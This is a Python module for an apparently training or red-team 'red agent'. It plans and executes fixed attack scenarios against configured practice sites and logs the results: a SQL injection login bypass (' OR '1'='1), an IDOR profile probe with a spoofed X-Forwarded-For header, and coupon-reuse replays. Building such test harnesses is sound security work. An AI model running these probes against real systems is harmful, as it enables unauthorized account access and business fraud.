from __future__ import annotations

import json
import os
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

import requests

from red_agent.ai_planner import RedAIPlanner, get_red_ai_settings
from red_agent.sql_attack import attack_sql_injection

SCHEMA_VERSION = "1.0.0"


def iso_now() -> str:
    return datetime.now(timezone.utc).isoformat()


def append_jsonl(path: Path, payload: dict[str, Any]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(payload, ensure_ascii=False) + "\n")


def read_json(path: Path) -> dict[str, Any]:
    if not path.exists():
        return {}
    try:
        payload = json.loads(path.read_text(encoding="utf-8"))
    except Exception:
        return {}
    return payload if isinstance(payload, dict) else {}


def write_json(path: Path, payload: dict[str, Any]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(payload, ensure_ascii=False, indent=2), encoding="utf-8")


SCENARIOS: list[dict[str, Any]] = [
    {
        "scenario_id": "SQLI_LOGIN_BYPASS",
        "site_key": "site1",
        "action_type": "sqli_login",
        "allowed_actions": [{"username": "admin", "password": "' OR '1'='1"}],
        "default_replay": False,
    },
    {
        "scenario_id": "IDOR_PROFILE_CROSS_USER",
        "site_key": "site2",
        "action_type": "idor_profile",
        "allowed_actions": [{"user_id": "1", "profile_id": 2}],
        "default_replay": True,
    },
    {
        "scenario_id": "BUSINESS_COUPON_REUSE",
        "site_key": "site3",
        "action_type": "coupon_reuse",
        "allowed_actions": [{"user_id": "promo-user-1", "coupon_id": "SAVE10"}],
        "default_replay": True,
    },
]


def _safe_int(value: Any, default: int = 0) -> int:
    try:
        return int(value)
    except (TypeError, ValueError):
        return default


def _env_flag(name: str) -> bool:
    raw = os.getenv(name)
    if raw is None:
        return False
    return raw.strip().lower() in {"1", "true", "yes", "y", "on"}


def _action_signature(step: dict[str, Any]) -> str:
    payload = {
        "scenario_id": str(step.get("scenario_id") or ""),
        "action_type": str(step.get("action_type") or ""),
        "selected_action": step.get("selected_action") or {},
    }
    return json.dumps(payload, ensure_ascii=False, sort_keys=True)


@dataclass
class RedStep:
    step_id: str
    scenario_id: str
    target_site: str
    target_base_url: str
    action_type: str
    allowed_actions: list[dict[str, Any]]
    selected_action: dict[str, Any]
    replay: bool

    def to_dict(self) -> dict[str, Any]:
        return {
            "step_id": self.step_id,
            "scenario_id": self.scenario_id,
            "target": {"site": self.target_site, "base_url": self.target_base_url},
            "action_type": self.action_type,
            "allowed_actions": list(self.allowed_actions),
            "selected_action": dict(self.selected_action),
            "replay": bool(self.replay),
        }


class RedMemory:
    def __init__(self, path: Path):
        self.path = Path(path)
        self.payload = read_json(self.path) if self.path else {}
        if not isinstance(self.payload.get("scenarios"), dict):
            self.payload["scenarios"] = {}
        self.payload["success_count"] = _safe_int(self.payload.get("success_count"), 0)
        self.payload["blocked_count"] = _safe_int(self.payload.get("blocked_count"), 0)
        if "cooldown_until" not in self.payload:
            self.payload["cooldown_until"] = None
        if "last_action_signature" not in self.payload:
            self.payload["last_action_signature"] = ""
        if "last_plan_source" not in self.payload:
            self.payload["last_plan_source"] = "deterministic"

    def attempts_for(self, scenario_id: str) -> int:
        entry = self.payload.get("scenarios", {}).get(scenario_id, {})
        try:
            return int(entry.get("attempts", 0))
        except Exception:
            return 0

    def record(
        self,
        *,
        scenario_id: str,
        status_code: int | None,
        result: str,
        replay_used: bool,
    ) -> None:
        scenarios = self.payload.setdefault("scenarios", {})
        entry = scenarios.get(scenario_id, {})
        attempts = int(entry.get("attempts", 0) or 0) + 1
        entry.update(
            {
                "attempts": attempts,
                "last_status_code": status_code,
                "last_result": str(result),
                "last_ts": iso_now(),
                "replay_used": bool(replay_used),
            }
        )
        scenarios[scenario_id] = entry
        outcome = str(result or "").upper()
        if outcome in {"SUCCESS", "OK"}:
            self.payload["success_count"] = _safe_int(self.payload.get("success_count"), 0) + 1
            self.payload["cooldown_until"] = None
        elif outcome in {"BLOCKED", "BLOCKED_OR_FIXED"}:
            self.payload["blocked_count"] = _safe_int(self.payload.get("blocked_count"), 0) + 1
            self.payload["cooldown_until"] = iso_now()
        self.payload["schema_version"] = SCHEMA_VERSION
        self.payload["updated_at"] = iso_now()

    def save(self) -> None:
        write_json(self.path, self.payload)

    def summary(self) -> dict[str, Any]:
        return {
            "success_count": _safe_int(self.payload.get("success_count"), 0),
            "blocked_count": _safe_int(self.payload.get("blocked_count"), 0),
            "cooldown_until": self.payload.get("cooldown_until"),
            "last_action_signature": self.payload.get("last_action_signature"),
            "last_plan_source": self.payload.get("last_plan_source"),
        }


class RedPlanner:
    def __init__(self, memory: RedMemory, targets: dict[str, str], ai_planner: RedAIPlanner | None = None):
        self.memory = memory
        self.targets = targets
        self.ai_planner = ai_planner or RedAIPlanner(get_red_ai_settings())
        self.last_plan_source = "deterministic"

    def _deterministic_steps(self) -> list[RedStep]:
        candidates: list[tuple[int, str, dict[str, Any]]] = []
        for scenario in SCENARIOS:
            base_url = self.targets.get(scenario["site_key"])
            if not base_url:
                continue
            attempts = self.memory.attempts_for(scenario["scenario_id"])
            candidates.append((attempts, scenario["scenario_id"], scenario))

        candidates.sort(key=lambda item: (item[0], item[1]))
        steps: list[RedStep] = []
        for index, (_, _, scenario) in enumerate(candidates, start=1):
            base_url = self.targets[scenario["site_key"]]
            allowed_actions = list(scenario["allowed_actions"])
            selected_action = allowed_actions[0] if allowed_actions else {}
            replay = bool(scenario.get("default_replay", False))
            steps.append(
                RedStep(
                    step_id=f"step_{index:02d}",
                    scenario_id=scenario["scenario_id"],
                    target_site=scenario["site_key"],
                    target_base_url=base_url,
                    action_type=scenario["action_type"],
                    allowed_actions=allowed_actions,
                    selected_action=selected_action,
                    replay=replay,
                )
            )
        return steps

    def _previous_attempts(self) -> list[dict[str, Any]]:
        attempts: list[dict[str, Any]] = []
        scenarios = self.memory.payload.get("scenarios", {})
        if not isinstance(scenarios, dict):
            return attempts
        for scenario_id, entry in scenarios.items():
            if not isinstance(entry, dict):
                continue
            attempts.append(
                {
                    "scenario_id": scenario_id,
                    "attempts": _safe_int(entry.get("attempts"), 0),
                    "last_status_code": entry.get("last_status_code"),
                    "last_result": entry.get("last_result"),
                    "last_ts": entry.get("last_ts"),
                    "replay_used": entry.get("replay_used"),
                }
            )
        attempts.sort(key=lambda item: str(item.get("scenario_id") or ""))
        return attempts

    def _build_ai_steps(self, ai_plan: dict[str, Any]) -> list[RedStep] | None:
        steps_payload = ai_plan.get("steps")
        if not isinstance(steps_payload, list) or not steps_payload:
            return None

        allowed_by_id = {scenario["scenario_id"]: scenario for scenario in SCENARIOS}
        used: set[str] = set()
        steps: list[RedStep] = []
        for index, entry in enumerate(steps_payload, start=1):
            if not isinstance(entry, dict):
                return None
            scenario_id = str(entry.get("scenario_id") or "").strip()
            if not scenario_id or scenario_id not in allowed_by_id:
                return None
            if scenario_id in used:
                return None
            scenario = allowed_by_id[scenario_id]
            base_url = self.targets.get(scenario["site_key"])
            if not base_url:
                return None
            action_type = str(entry.get("action_type") or "").strip()
            if action_type != scenario["action_type"]:
                return None
            selected_action = entry.get("selected_action")
            if not isinstance(selected_action, dict):
                return None
            allowed_actions = list(scenario["allowed_actions"])
            if selected_action not in allowed_actions:
                return None
            replay = bool(entry.get("replay", scenario.get("default_replay", False)))
            steps.append(
                RedStep(
                    step_id=f"step_{index:02d}",
                    scenario_id=scenario["scenario_id"],
                    target_site=scenario["site_key"],
                    target_base_url=base_url,
                    action_type=scenario["action_type"],
                    allowed_actions=allowed_actions,
                    selected_action=selected_action,
                    replay=replay,
                )
            )
            used.add(scenario_id)
        return steps if steps else None

    def _build_plan(self, run_id: str, strategy: str, steps: list[RedStep]) -> dict[str, Any]:
        return {
            "schema_version": SCHEMA_VERSION,
            "run_id": run_id,
            "generated_at": iso_now(),
            "strategy": strategy,
            "steps": [step.to_dict() for step in steps],
        }

    def plan(self, run_id: str, run_mode: str = "defended") -> dict[str, Any]:
        deterministic_steps = self._deterministic_steps()
        plan = self._build_plan(run_id, "least_attempts_first", deterministic_steps)
        self.last_plan_source = "deterministic"

        ai_plan = None
        if self.ai_planner and self.ai_planner.settings.enabled:
            ai_plan = self.ai_planner.request_plan(
                run_mode=run_mode,
                scenarios=list(SCENARIOS),
                previous_attempts=self._previous_attempts(),
                memory_summary=self.memory.summary(),
            )

        if isinstance(ai_plan, dict):
            ai_steps = self._build_ai_steps(ai_plan)
            if ai_steps:
                plan = self._build_plan(run_id, "ai_planner", ai_steps)
                self.last_plan_source = "ai"

        return plan


class RedExecutor:
    def __init__(self, run_id: str, red_log_path: Path):
        self.run_id = run_id
        self.red_log_path = Path(red_log_path)

    def _idor_probe(
        self,
        base_url: str,
        *,
        user_id: str,
        profile_id: int,
        session_id: str,
        attempt: str,
        ip: str = "203.0.113.77",
    ) -> dict[str, Any]:
        target = f"{base_url.rstrip('/')}/profile/{profile_id}"
        headers = {
            "X-User-Id": str(user_id),
            "X-Session-Id": session_id,
            "X-Forwarded-For": ip,
        }
        payload: dict[str, Any] = {
            "event": "RED_ATTACK_IDOR",
            "ts": iso_now(),
            "run_id": self.run_id,
            "target": target,
            "attempt": attempt,
            "headers": {key: value for key, value in headers.items() if key != "X-Forwarded-For"},
        }
        try:
            response = requests.get(target, headers=headers, timeout=5)
            payload.update(
                {
                    "status_code": response.status_code,
                    "contains_secret": "secret" in (response.text or "").lower(),
                    "result": "SUCCESS" if response.status_code == 200 else "BLOCKED_OR_FIXED",
                }
            )
        except requests.RequestException as exc:
            payload.update(
                {
                    "status_code": None,
                    "contains_secret": False,
                    "result": "ERROR",
                    "error": str(exc),
                }
            )
        append_jsonl(self.red_log_path, payload)
        return payload

    def _business_probe(
        self,
        base_url: str,
        *,
        user_id: str,
        coupon_id: str,
        session_id: str,
        replay: bool,
        ip: str = "203.0.113.88",
    ) -> dict[str, Any]:
        target = f"{base_url.rstrip('/')}/apply-coupon"
        headers = {
            "X-User-Id": str(user_id),
            "X-Session-Id": session_id,
            "X-Forwarded-For": ip,
        }
        attempts: list[dict[str, Any]] = []
        attempt_count = 3 if replay else 1
        for index in range(1, attempt_count + 1):
            payload: dict[str, Any] = {
                "event": "RED_ATTACK_BUSINESS",
                "ts": iso_now(),
                "run_id": self.run_id,
                "target": target,
                "attempt": index,
                "coupon_id": coupon_id,
                "user_id": user_id,
            }
            try:
                response = requests.post(
                    target,
                    json={"user_id": user_id, "coupon_id": coupon_id},
                    headers=headers,
                    timeout=5,
                )
                payload.update(
                    {
                        "status_code": response.status_code,
                        "result": "OK" if response.status_code == 200 else "BLOCKED_OR_FIXED",
                    }
                )
            except requests.RequestException as exc:
                payload.update(
                    {
                        "status_code": None,
                        "result": "ERROR",
                        "error": str(exc),
                    }
                )
            attempts.append(payload)
            append_jsonl(self.red_log_path, payload)

        blocked = any(attempt.get("status_code") not in {200, None} for attempt in attempts[1:])
        replay_blocked = blocked
        return {
            "attempts": attempts,
            "session_id": session_id,
            "user_id": user_id,
            "coupon_id": coupon_id,
            "blocked": blocked,
            "replay_blocked": replay_blocked,
        }

    def execute_step(self, step: dict[str, Any]) -> dict[str, Any]:
        scenario_id = str(step.get("scenario_id"))
        action_type = str(step.get("action_type"))
        target = step.get("target", {}) or {}
        base_url = str(target.get("base_url") or "").strip()
        selected_action = step.get("selected_action", {}) or {}
        replay = bool(step.get("replay", False))

        if action_type == "sqli_login":
            username = str(selected_action.get("username") or "admin")
            password = str(selected_action.get("password") or "' OR '1'='1")
            result = attack_sql_injection(base_url=base_url, username=username, password=password)
            return {
                "scenario_id": scenario_id,
                "action_type": action_type,
                "primary": result,
                "replay": None,
                "ok": result.get("status_code") is not None,
                "replay_ok": None,
                "summary": {
                    "status_code": result.get("status_code"),
                    "result": result.get("result"),
                },
            }

        if action_type == "idor_profile":
            user_id = str(selected_action.get("user_id") or "1")
            profile_id = int(selected_action.get("profile_id") or 2)
            session_id = f"red-idor-{self.run_id}"
            initial = self._idor_probe(
                base_url,
                user_id=user_id,
                profile_id=profile_id,
                session_id=session_id,
                attempt="initial",
            )
            replay_payload = None
            if replay:
                replay_payload = self._idor_probe(
                    base_url,
                    user_id=user_id,
                    profile_id=profile_id,
                    session_id=session_id,
                    attempt="replay",
                )
            return {
                "scenario_id": scenario_id,
                "action_type": action_type,
                "primary": initial,
                "replay": replay_payload,
                "ok": initial.get("status_code") is not None,
                "replay_ok": replay_payload.get("status_code") is not None if replay_payload else None,
                "summary": {
                    "status_code": initial.get("status_code"),
                    "result": initial.get("result"),
                },
            }

        if action_type == "coupon_reuse":
            user_id = str(selected_action.get("user_id") or "promo-user-1")
            coupon_id = str(selected_action.get("coupon_id") or "SAVE10").upper()
            session_id = f"red-business-{self.run_id}"
            result = self._business_probe(
                base_url,
                user_id=user_id,
                coupon_id=coupon_id,
                session_id=session_id,
                replay=replay,
            )
            primary_status = None
            if result.get("attempts"):
                primary_status = result["attempts"][0].get("status_code")
            return {
                "scenario_id": scenario_id,
                "action_type": action_type,
                "primary": result,
                "replay": None,
                "ok": primary_status is not None,
                "replay_ok": None,
                "summary": {
                    "status_code": primary_status,
                    "result": "BLOCKED" if result.get("replay_blocked") else "OK",
                },
            }

        return {
            "scenario_id": scenario_id,
            "action_type": action_type,
            "primary": {},
            "replay": None,
            "ok": False,
            "replay_ok": None,
            "summary": {"status_code": None, "result": "UNSUPPORTED_ACTION"},
        }


class RedAgent:
    def __init__(
        self,
        *,
        run_id: str,
        targets: dict[str, str],
        plan_path: Path,
        memory_path: Path,
        red_log_path: Path,
    ):
        self.run_id = run_id
        self.targets = {key: value for key, value in targets.items() if value}
        self.plan_path = Path(plan_path)
        self.memory = RedMemory(Path(memory_path))
        self.executor = RedExecutor(run_id=run_id, red_log_path=Path(red_log_path))
        self.planner = RedPlanner(self.memory, self.targets)

    def plan(self, run_mode: str = "defended") -> dict[str, Any]:
        if _env_flag("RED_AUTONOMOUS_MODE"):
            site_id = os.getenv("RED_AUTONOMOUS_SITE", "site1").strip() or "site1"
            logs_dir = self.plan_path.parent.parent
            from red_agent.autonomous_runner import run_red_autonomous

            return run_red_autonomous(run_id=self.run_id, site_id=site_id, logs_dir=logs_dir)

        plan = self.planner.plan(self.run_id, run_mode=run_mode)
        self.memory.payload.setdefault("schema_version", SCHEMA_VERSION)
        self.memory.payload.setdefault("updated_at", iso_now())
        self.memory.payload["last_plan_source"] = self.planner.last_plan_source
        self.memory.save()
        write_json(self.plan_path, plan)
        return plan

    def execute_step(self, step: dict[str, Any]) -> dict[str, Any]:
        result = self.executor.execute_step(step)
        summary = result.get("summary", {}) or {}
        self.memory.record(
            scenario_id=str(result.get("scenario_id")),
            status_code=summary.get("status_code"),
            result=str(summary.get("result") or ""),
            replay_used=bool(step.get("replay")),
        )
        self.memory.payload["last_action_signature"] = _action_signature(step)
        self.memory.payload["updated_at"] = iso_now()
        self.memory.save()
        return result
